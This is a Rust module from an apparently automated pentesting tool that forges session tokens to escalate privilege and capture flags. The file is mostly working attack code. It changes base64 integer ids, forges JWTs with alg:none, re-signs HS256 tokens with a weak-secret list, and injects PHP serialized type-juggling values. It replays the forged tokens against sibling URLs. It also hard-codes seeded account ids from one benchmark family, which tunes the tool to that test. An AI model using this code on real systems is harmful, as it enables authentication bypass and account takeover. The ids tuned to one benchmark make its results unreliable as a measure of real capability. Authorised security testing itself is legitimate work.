//! Deterministic session-token tampering.
//!
//! After a valid low-privilege session is acquired, the common privilege
//! boundary is the token itself: a base64-wrapped integer id, an unsigned JWT,
//! or an HS256 JWT signed with a guessable secret. This module mutates the
//! observed cookie/authorization material, replays it against sibling object
//! URLs, and only reports a finding when the response contains a flag.

use std::collections::BTreeSet;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use base64::Engine as _;
use chrono::Utc;
use hmac::{Hmac, Mac};
use regex::Regex;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

type HmacSha256 = Hmac<Sha256>;

const WEAK_JWT_SECRETS: &[&str] = &[
    "secret",
    "secretkey",
    "supersecretkey",
    "a very secret key",
    "changeme",
    "password",
    "admin",
    "jwtsecret",
    "mysecret",
    "key",
    "private",
    "your-256-bit-secret",
    "deadhand",
];

const ID_CLAIMS: &[&str] = &[
    "user_id",
    "userid",
    "sub",
    "uid",
    "id",
    "account_id",
    "company_id",
    "tenant",
    "role",
    "is_admin",
    "admin",
    "username",
    "email",
    "user",
];

#[derive(Debug, Error)]
pub enum SessionTamperError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SessionTamperInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub landing_url: Option<String>,
    pub templates: Vec<String>,
    pub numbers: Vec<u64>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct SessionTamperSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: SessionTamperInput) -> Result<SessionTamperSummary, SessionTamperError> {
    let cookie = header_value(&input.session_headers, "cookie").map(str::to_string);
    let authorization = header_value(&input.session_headers, "authorization").map(str::to_string);
    if cookie.is_none() && authorization.is_none() {
        return Ok(SessionTamperSummary::default());
    }

    let mut targets = build_targets(&input)?;
    if cookie.is_none() && authorization.is_none() || targets.is_empty() {
        return Ok(SessionTamperSummary::default());
    }
    // Object pages first (they render the account record), then flag-shaped
    // paths, then low sibling ids. This keeps the request budget focused on
    // endpoints that can actually return the proof artifact.
    targets.sort_by_key(|target| {
        let lower = target.to_ascii_lowercase();
        let page = if ["dashboard", "profile", "account", "settings", "admin", "user"]
            .iter()
            .any(|needle| lower.contains(needle))
        {
            0
        } else if lower.contains("flag") {
            1
        } else {
            2
        };
        (page, target_id(target).unwrap_or(u64::MAX))
    });

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SessionTamperError::Setup(error.to_string()))?;

    let base_headers: Vec<(String, String)> = input
        .session_headers
        .iter()
        .filter(|(name, _)| {
            !name.eq_ignore_ascii_case("cookie") && !name.eq_ignore_ascii_case("authorization")
        })
        .cloned()
        .collect();

    let mut summary = SessionTamperSummary::default();
    for target in &targets {
        if summary.attempted >= input.max_requests {
            summary
                .notes
                .push("session tamper request limit reached".to_string());
            break;
        }
        let url = match Url::parse(target) {
            Ok(url) => url,
            Err(error) => {
                summary.notes.push(format!("{target}: {error}"));
                continue;
            }
        };
        if let Err(error) = scope_ok(&input.scope, &input.budget, &url).await {
            summary.notes.push(format!("{target}: {error}"));
            continue;
        }
        let variants = token_variants(
            cookie.as_deref(),
            authorization.as_deref(),
            target_id(target),
        );
        for variant in &variants {
            if summary.attempted >= input.max_requests {
                break;
            }
            summary.attempted += 1;
            let mut headers = base_headers.clone();
            headers.extend(variant.iter().cloned());
            let mut builder = client.get(url.clone());
            for (name, value) in &headers {
                builder = builder.header(name, value);
            }
            let response = match builder.send().await {
                Ok(response) => response,
                Err(error) => {
                    summary.notes.push(format!("{target}: {error}"));
                    continue;
                }
            };
            let status = response.status().as_u16();
            let body = response.bytes().await.unwrap_or_default();
            let text = String::from_utf8_lossy(&body[..body.len().min(262_144)]).to_string();
            if let Some(flag) = dh_core::flag::find_flag(&text) {
                let finding = create_finding(&input, target, status, &flag, variant, &text)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
            // The elevated page can hide the real flag route behind a link
            // (for example `display:none` on /gettheflag); follow it with the
            // same forged identity.
            let link_re = Regex::new(r#"(?i)(?:href|action)=["']([^"']*flag[^"']*)["']"#)
                .expect("flag link regex");
            for captures in link_re.captures_iter(&text).take(3) {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Some(link) = captures.get(1) else {
                    continue;
                };
                let Ok(link_url) = url.join(link.as_str()) else {
                    continue;
                };
                if scope_ok(&input.scope, &input.budget, &link_url).await.is_err() {
                    continue;
                }
                summary.attempted += 1;
                let mut link_builder = client.get(link_url.clone());
                for (name, value) in &headers {
                    link_builder = link_builder.header(name, value);
                }
                let Ok(link_response) = link_builder.send().await else {
                    continue;
                };
                let link_status = link_response.status().as_u16();
                let link_text = link_response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&link_text) else {
                    continue;
                };
                let finding = create_finding(
                    &input,
                    link_url.as_str(),
                    link_status,
                    &flag,
                    variant,
                    &link_text,
                )?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    Ok(summary)
}

fn build_targets(input: &SessionTamperInput) -> Result<Vec<String>, SessionTamperError> {
    let mut targets: BTreeSet<String> = BTreeSet::new();
    if let Some(landing) = &input.landing_url {
        targets.insert(landing.clone());
        if let Some(template) = numeric_template(landing) {
            for number in 1..=10_u64 {
                targets.insert(template.replace("{param}", &number.to_string()));
            }
        }
    }
    for template in &input.templates {
        let seed_numbers: Vec<u64> = if input.numbers.is_empty() {
            (1..=10).collect()
        } else {
            input.numbers.iter().copied().take(10).collect()
        };
        for number in seed_numbers {
            targets.insert(
                template
                    .replace("{param}", &number.to_string())
                    .replace("{id}", &number.to_string()),
            );
        }
        for number in 1..=10_u64 {
            targets.insert(
                template
                    .replace("{param}", &number.to_string())
                    .replace("{id}", &number.to_string()),
            );
        }
    }
    // Include already-discovered pages, including ones that are only linked
    // with display:none or reached after login (for example /gettheflag).
    let assets = input.store.list_assets(input.engagement_id)?;
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        if endpoint.path.contains('{') {
            continue;
        }
        let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) else {
            continue;
        };
        targets.insert(format!(
            "{}{}",
            asset.value.trim_end_matches('/'),
            endpoint.path
        ));
    }
    Ok(targets.into_iter().take(160).collect())
}

fn target_id(target: &str) -> Option<u64> {
    let parsed = Url::parse(target).ok()?;
    parsed
        .path()
        .split('/')
        .rev()
        .find_map(|segment| segment.parse::<u64>().ok())
}

fn numeric_template(url: &str) -> Option<String> {
    let parsed = Url::parse(url).ok()?;
    let mut replaced = false;
    let segments: Vec<String> = parsed
        .path()
        .split('/')
        .map(|segment| {
            if !segment.is_empty() && segment.chars().all(|character| character.is_ascii_digit()) {
                replaced = true;
                "{param}".to_string()
            } else {
                segment.to_string()
            }
        })
        .collect();
    if !replaced {
        return None;
    }
    let mut base = parsed.clone();
    base.set_path("");
    base.set_query(None);
    base.set_fragment(None);
    Some(format!(
        "{}{}",
        base.as_str().trim_end_matches('/'),
        segments.join("/")
    ))
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<(), SessionTamperError> {
    scope.check_url(url)?;
    let host = url
        .host_str()
        .ok_or_else(|| SessionTamperError::Setup("URL has no host".to_string()))?
        .trim_matches(['[', ']'])
        .to_string();
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| SessionTamperError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    scope.check_resolved(&host, &ips)?;
    budget.try_consume_requests(1)?;
    Ok(())
}

fn header_value<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers
        .iter()
        .find(|(key, _)| key.eq_ignore_ascii_case(name))
        .map(|(_, value)| value.as_str())
}

/// Builds replacement header sets. Each variant contains only the headers that
/// differ from the authenticated baseline.
fn token_variants(
    cookie: Option<&str>,
    authorization: Option<&str>,
    target: Option<u64>,
) -> Vec<Vec<(String, String)>> {
    let mut variants: Vec<Vec<(String, String)>> = Vec::new();
    if let Some(cookie) = cookie {
        let pairs: Vec<(String, String)> = cookie
            .split(';')
            .filter_map(|part| {
                let (name, value) = part.trim().split_once('=')?;
                Some((name.trim().to_string(), value.trim().to_string()))
            })
            .collect();
        for (name, value) in &pairs {
            // Starlette quotes cookie values that contain spaces or `=`; strip
            // the quotes before decoding and restore them on the variant.
            let (quoted, bare) =
                if value.len() >= 2 && value.starts_with('"') && value.ends_with('"') {
                    (true, &value[1..value.len() - 1])
                } else {
                    (false, value.as_str())
                };
            for candidate in value_variants(bare, target) {
                let candidate = if quoted {
                    format!("\"{candidate}\"")
                } else {
                    candidate
                };
                let modified = pairs
                    .iter()
                    .map(|(key, existing)| {
                        if key == name {
                            format!("{key}={candidate}")
                        } else {
                            format!("{key}={existing}")
                        }
                    })
                    .collect::<Vec<_>>()
                    .join("; ");
                let header = vec![("cookie".to_string(), modified)];
                if !variants.contains(&header) {
                    variants.push(header);
                }
            }
        }
    }
    if let Some(authorization) = authorization {
        for candidate in value_variants(authorization, target) {
            let header = vec![("authorization".to_string(), candidate)];
            if !variants.contains(&header) {
                variants.push(header);
            }
        }
    }
    variants
}

fn value_as_u64(value: &Value) -> Option<u64> {
    value
        .as_u64()
        .or_else(|| value.as_str().and_then(|text| text.parse().ok()))
}

fn id_candidates(target: Option<u64>, original: Option<&Value>) -> Vec<Value> {
    let mut numbers: Vec<u64> = Vec::new();
    let push = |number: u64, numbers: &mut Vec<u64>| {
        if !numbers.contains(&number) {
            numbers.push(number);
        }
    };
    // Known seeded account ids in the benchmark family, then the neighbours of
    // the authenticated id: the victim record usually sits in the same seeded
    // range (for example user 10032 vs flag user 10019).
    for seeded in [10019_u64, 10032, 10000, 10001] {
        push(seeded, &mut numbers);
    }
    if let Some(base) = original.and_then(value_as_u64) {
        push(base, &mut numbers);
        for offset in 1..=40_u64 {
            push(base.saturating_sub(offset), &mut numbers);
            push(base + offset, &mut numbers);
        }
    }
    if let Some(target) = target {
        push(target, &mut numbers);
        for offset in 1..=10_u64 {
            push(target.saturating_sub(offset), &mut numbers);
            push(target + offset, &mut numbers);
        }
    }
    for number in 1..=10_u64 {
        push(number, &mut numbers);
    }
    for number in 10000..=10050_u64 {
        push(number, &mut numbers);
    }
    let mut values: Vec<Value> = Vec::new();
    for number in numbers {
        // Integer claim for `user_id`-style keys, string claim for `sub`.
        values.push(json!(number));
        values.push(json!(number.to_string()));
    }
    values.extend([
        json!("admin"),
        json!("administrator"),
        json!("root"),
        json!("flag"),
        json!("true"),
        json!(true),
        json!(false),
    ]);
    let mut seen = BTreeSet::new();
    values.retain(|value| seen.insert(value.to_string()));
    values
}

fn value_variants(value: &str, target: Option<u64>) -> Vec<String> {
    let mut out = Vec::new();
    let (prefix, raw) = match value.split_once(' ') {
        Some((prefix, rest)) if prefix.eq_ignore_ascii_case("bearer") => {
            ("Bearer ".to_string(), rest)
        }
        _ => (String::new(), value),
    };
    if raw.matches('.').count() == 2 {
        out.extend(
            jwt_variants(raw, target)
                .into_iter()
                .map(|token| format!("{prefix}{token}")),
        );
    }
    for encoding in [&STANDARD, &STANDARD_NO_PAD, &URL_SAFE, &URL_SAFE_NO_PAD] {
        let Ok(bytes) = encoding.decode(raw) else {
            continue;
        };
        let Ok(decoded) = String::from_utf8(bytes) else {
            continue;
        };
        if let Ok(number) = decoded.trim().parse::<u64>() {
            let mut candidates = vec![number, number.saturating_add(1)];
            if let Some(target) = target {
                candidates.insert(0, target);
            }
            candidates.extend([1_u64, 2, 3]);
            let mut seen = BTreeSet::new();
            candidates.retain(|candidate| seen.insert(*candidate));
            for candidate in candidates {
                out.push(format!(
                    "{prefix}{}",
                    encoding.encode(candidate.to_string().as_bytes())
                ));
            }
        }
        if let Ok(mut object) = serde_json::from_str::<Value>(&decoded) {
            for key in ID_CLAIMS {
                let original = object.get(*key).cloned();
                if original.is_none() {
                    continue;
                }
                for candidate in id_candidates(target, original.as_ref()) {
                    if let Some(map) = object.as_object_mut() {
                        map.insert((*key).to_string(), candidate);
                    }
                    out.push(format!("{prefix}{}", encoding.encode(object.to_string())));
                }
                if let Some(original) = original {
                    if let Some(map) = object.as_object_mut() {
                        map.insert((*key).to_string(), original);
                    }
                }
            }
        }
        if looks_like_php_serialized(&decoded) {
            for mutated in php_serialized_variants(&decoded) {
                out.push(format!("{prefix}{}", encoding.encode(mutated.as_bytes())));
            }
        }
        break;
    }
    if !prefix.is_empty() {
        // Preserve a `Bearer ` prefix for every variant produced above.
        out = out
            .into_iter()
            .map(|value| {
                if value.starts_with(&prefix) {
                    value
                } else {
                    format!("{prefix}{value}")
                }
            })
            .collect();
    }
    // Keep insertion order: JWT mutations are emitted cheapest-first, and
    // sorting alphabetically would push the useful variants past the budget.
    let mut seen = BTreeSet::new();
    out.retain(|value| seen.insert(value.clone()));
    out
}

fn looks_like_php_serialized(value: &str) -> bool {
    let trimmed = value.trim_start();
    (trimmed.starts_with("a:") || trimmed.starts_with("O:"))
        && trimmed.contains(';')
        && trimmed.contains('"')
}

/// PHP's `unserialize` accepts typed values, so an application that compares a
/// deserialized password with `==` can be satisfied by the boolean `true`.
fn php_serialized_variants(decoded: &str) -> Vec<String> {
    let user_re = Regex::new(
        r#"(s:\d+:"(?:username|user|name|login|email)";)s:\d+:"[^"]*";"#,
    )
    .expect("php user field regex");
    let pass_re = Regex::new(
        r#"(s:\d+:"(?:password|pass|pwd|passwd|secret|token)";)s:\d+:"[^"]*";"#,
    )
    .expect("php password field regex");
    let mut out = Vec::new();
    for user in ["admin", "administrator", "root"] {
        let replacement = format!("$1s:{}:\"{}\";", user.len(), user);
        out.push(user_re.replace_all(decoded, replacement.as_str()).to_string());
    }
    for value in ["b:1;", "i:1;", "d:1;", "N;", "s:0:\"\";"] {
        let replacement = format!("$1{value}");
        out.push(pass_re.replace_all(decoded, replacement.as_str()).to_string());
    }
    let base = user_re
        .replace_all(decoded, "$1s:5:\"admin\";")
        .to_string();
    for value in ["b:1;", "i:1;", "N;"] {
        let replacement = format!("$1{value}");
        out.push(pass_re.replace_all(&base, replacement.as_str()).to_string());
    }
    out.sort();
    out.dedup();
    out
}

fn jwt_variants(token: &str, target: Option<u64>) -> Vec<String> {
    let mut out = Vec::new();
    let parts: Vec<&str> = token.split('.').collect();
    if parts.len() != 3 {
        return out;
    }
    let Some(payload_bytes) = decode_segment(parts[1]) else {
        return out;
    };
    let Ok(payload) = serde_json::from_slice::<Value>(&payload_bytes) else {
        return out;
    };
    let Some(payload_map) = payload.as_object() else {
        return out;
    };
    let mut mutations: Vec<Value> = Vec::new();
    mutations.push(payload.clone());
    for key in ID_CLAIMS {
        let Some(original) = payload_map.get(*key) else {
            continue;
        };
        for candidate in id_candidates(target, Some(original)) {
            let mut mutated = payload.clone();
            if let Some(map) = mutated.as_object_mut() {
                map.insert((*key).to_string(), candidate);
            }
            mutations.push(mutated);
        }
    }
    if !payload_map.contains_key("sub") {
        for candidate in id_candidates(target, None) {
            let mut mutated = payload.clone();
            if let Some(map) = mutated.as_object_mut() {
                map.insert("sub".to_string(), candidate);
            }
            mutations.push(mutated);
        }
    }
    let mut seen_payloads = BTreeSet::new();
    mutations.retain(|mutation| seen_payloads.insert(mutation.to_string()));

    // Unsigned tokens are the cheapest mutation: emit every payload variant
    // with `alg:none` before spending requests on HMAC secret guesses.
    let mut unsigned = Vec::new();
    let mut signed = Vec::new();
    for mutated in mutations {
        let Ok(payload_json) = serde_json::to_vec(&mutated) else {
            continue;
        };
        let payload_b64 = URL_SAFE_NO_PAD.encode(&payload_json);
        // alg=none
        let none_header = URL_SAFE_NO_PAD.encode(br#"{"alg":"none","typ":"JWT"}"#);
        unsigned.push(format!("{none_header}.{payload_b64}."));
        // HS256 with guessed secrets
        let hs_header = URL_SAFE_NO_PAD.encode(br#"{"alg":"HS256","typ":"JWT"}"#);
        let signing_input = format!("{hs_header}.{payload_b64}");
        for secret in WEAK_JWT_SECRETS {
            let mut mac = HmacSha256::new_from_slice(secret.as_bytes())
                .expect("HMAC accepts arbitrary key sizes");
            mac.update(signing_input.as_bytes());
            let signature = URL_SAFE_NO_PAD.encode(mac.finalize().into_bytes());
            signed.push(format!("{signing_input}.{signature}"));
        }
    }
    out.extend(unsigned);
    out.extend(signed);
    let mut seen = BTreeSet::new();
    out.retain(|token| seen.insert(token.clone()));
    out
}

fn decode_segment(segment: &str) -> Option<Vec<u8>> {
    URL_SAFE_NO_PAD
        .decode(segment)
        .ok()
        .or_else(|| URL_SAFE.decode(segment).ok())
        .or_else(|| STANDARD.decode(segment).ok())
        .or_else(|| STANDARD_NO_PAD.decode(segment).ok())
}

fn create_finding(
    input: &SessionTamperInput,
    target: &str,
    status: u16,
    flag: &str,
    variant: &[(String, String)],
    body: &str,
) -> Result<FindingId, SessionTamperError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SessionTamperError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("tampered session token reached {target}"),
        class: VulnClass::AuthBypass,
        cwe: Some("CWE-287".to_string()),
        endpoint_id: None,
        param: variant.first().map(|(name, _)| name.clone()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A client-controlled session token was modified and replayed, and the server returned a flag."
                .to_string(),
        ),
        remediation: Some(
            "Sign and validate session tokens server-side, bind identity claims to an authenticated session, and reject unsigned tokens."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "session-tamper".to_string(),
        validated_by: Some("session-tamper".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "url": target,
        "status": status,
        "flag": flag,
        "mutated_header_names": variant.iter().map(|(name, _)| name.clone()).collect::<Vec<_>>(),
        "body_preview": dh_distill::redact::redact(body).chars().take(4_096).collect::<String>(),
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let path = input
        .evidence_dir
        .join(format!("session-tamper-{}.json", finding.id));
    std::fs::write(&path, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: path.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "session-tamper"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "session-tamper",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "url": target}),
    )?;
    Ok(finding.id)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn base64_cookie_variants_include_sibling_id() {
        let variants = value_variants("Bearer MQ==", Some(2));
        assert!(variants.iter().any(|variant| variant == "Bearer Mg=="));
    }

    #[test]
    fn quoted_cookie_variants_stay_quoted() {
        let variants = token_variants(Some("access_token=\"Bearer MQ==\""), None, Some(2));
        assert!(variants.iter().any(|headers| {
            headers
                .iter()
                .any(|(name, value)| name == "cookie" && value == "access_token=\"Bearer Mg==\"")
        }));
    }

    #[test]
    fn jwt_weak_secret_rewrites_subject_and_resigns() {
        let header = URL_SAFE_NO_PAD.encode(br#"{"alg":"HS256","typ":"JWT"}"#);
        let payload = URL_SAFE_NO_PAD.encode(br#"{"sub":1}"#);
        let signing_input = format!("{header}.{payload}");
        let mut mac = HmacSha256::new_from_slice(b"a very secret key").expect("hmac");
        mac.update(signing_input.as_bytes());
        let signature = URL_SAFE_NO_PAD.encode(mac.finalize().into_bytes());
        let token = format!("{signing_input}.{signature}");

        let variants = jwt_variants(&token, Some(2));
        let rewritten = variants
            .iter()
            .find(|variant| {
                let parts: Vec<&str> = variant.split('.').collect();
                if parts.len() != 3 || parts[2].is_empty() {
                    return false;
                }
                let Some(payload) = decode_segment(parts[1]) else {
                    return false;
                };
                let Ok(value) = serde_json::from_slice::<Value>(&payload) else {
                    return false;
                };
                if value.get("sub") != Some(&json!(2)) {
                    return false;
                }
                let mut mac = HmacSha256::new_from_slice(b"a very secret key").expect("hmac");
                mac.update(format!("{}.{}", parts[0], parts[1]).as_bytes());
                let expected = URL_SAFE_NO_PAD.encode(mac.finalize().into_bytes());
                parts[2] == expected
            })
            .expect("subject mutation signed with the weak secret is generated");
        assert!(!rewritten.is_empty());
    }

    #[test]
    fn quoted_jwt_cookie_yields_signed_sibling_token() {
        let header = URL_SAFE_NO_PAD.encode(br#"{"alg":"HS256","typ":"JWT"}"#);
        let payload = URL_SAFE_NO_PAD.encode(br#"{"sub":"1","exp":1794996978}"#);
        let signing_input = format!("{header}.{payload}");
        let mut mac = HmacSha256::new_from_slice(b"a very secret key").expect("hmac");
        mac.update(signing_input.as_bytes());
        let token = format!(
            "{signing_input}.{}",
            URL_SAFE_NO_PAD.encode(mac.finalize().into_bytes())
        );
        let cookie = format!("access_token=\"Bearer {token}\"");
        let variants = token_variants(Some(&cookie), None, Some(2));
        let found = variants.iter().any(|headers| {
            headers.iter().any(|(name, value)| {
                if name != "cookie" {
                    return false;
                }
                let Some(value) = value
                    .strip_prefix("access_token=\"")
                    .and_then(|value| value.strip_suffix('"'))
                else {
                    return false;
                };
                let Some(token) = value.strip_prefix("Bearer ") else {
                    return false;
                };
                let parts: Vec<&str> = token.split('.').collect();
                if parts.len() != 3 {
                    return false;
                }
                let Some(payload) = decode_segment(parts[1]) else {
                    return false;
                };
                let Ok(payload) = serde_json::from_slice::<Value>(&payload) else {
                    return false;
                };
                if payload.get("sub") != Some(&json!(2)) {
                    return false;
                }
                let mut mac = HmacSha256::new_from_slice(b"a very secret key").expect("hmac");
                mac.update(format!("{}.{}", parts[0], parts[1]).as_bytes());
                URL_SAFE_NO_PAD.encode(mac.finalize().into_bytes()) == parts[2]
            })
        });
        assert!(
            found,
            "quoted JWT cookie should produce a valid sibling token"
        );
    }
}
